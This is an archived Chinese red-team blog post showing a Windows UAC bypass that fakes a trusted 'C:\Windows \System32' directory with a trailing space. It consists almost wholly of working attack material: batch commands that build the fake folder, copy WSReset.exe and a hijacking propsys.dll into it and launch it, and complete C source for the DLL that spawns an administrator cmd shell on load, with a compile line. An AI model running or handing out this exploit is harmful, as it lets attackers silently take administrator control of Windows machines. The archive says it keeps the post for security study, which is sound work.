---
title: UAC_bypass_windows_store 通过模拟可信目录绕过UAC
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/UAC-bypass-windows-store.html
published_at: '2019-08-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: <https://github.com/sailay1996/UACbypasswindowsstore> <https://github.com/sailay1996/UACbypasswindowsstore> 类似参考例子
  通过模拟可信目录绕过UAC :<https://3gstudent.github.io/3...
license: 版权归原作者所有
content_hash: sha256:0dce8c992a0ee0154a21656783cb2963839d6f1ba2f8e12730fdd0437cd209ae
---

> **原文标题**：UAC_bypass_windows_store 通过模拟可信目录绕过UAC
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/UAC-bypass-windows-store.html>
> **发布日期**：2019-08-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20190823_205947.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/9CD16C9C-BEB0-4A2D-BFF7-3042A5136CCC.png)

<https://github.com/sailay1996/UAC_bypass_windows_store>

```stylus
mkdir "\\?\C:\Windows "
mkdir "\\?\C:\Windows \System32"
copy "C:\Windows\System32\WSReset.exe" "C:\Windows \System32\"
copy "propsys.dll" "C:\Windows \System32\"
"C:\Windows \System32\WSReset.exe"
```

```stylus
#include <windows.h>
#include <Winuser.h>

// x86-w64-mingw32-gcc -shared -o propsys.dll propsys.c -lcomctl32 -Wl,--subsystem,windows

//  @404death

int sailayv(){
    MessageBox(0, "Spawnning shell as Administrator", "pwned!!!", MB_OK);
    WinExec("cmd.exe /k C:\\windows\\system32\\cmd.exe", 0);
//    ExitProcess(0);
    return 0;
}

BOOL WINAPI DllMain (HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
  if (fdwReason == DLL_PROCESS_ATTACH)
  {
    sailayv();
  }

  return TRUE;
}
```

<https://github.com/sailay1996/UAC_bypass_windows_store>

类似参考例子 通过模拟可信目录绕过UAC :<https://3gstudent.github.io/3gstudent.github.io/%E9%80%9A%E8%BF%87%E6%A8%A1%E6%8B%9F%E5%8F%AF%E4%BF%A1%E7%9B%AE%E5%BD%95%E7%BB%95%E8%BF%87UAC%E7%9A%84%E5%88%A9%E7%94%A8%E5%88%86%E6%9E%90/>
